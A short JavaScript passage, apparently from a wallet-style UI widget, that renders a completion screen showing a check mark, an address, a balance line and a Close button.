  root.replaceChildren(
    h('div', { class: 'wf-body' },
      h('div', { class: 'wf-done' },
        h('div', { class: 'wf-check' }, '✓'),
        h('p', { class: 'wf-addr' }, ctx.addr?.address ?? ctx.derived ?? ''),
        h('p', { class: 'wf-bal' }, wcLine))),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => close(root) }, 'Close')),
  );
}
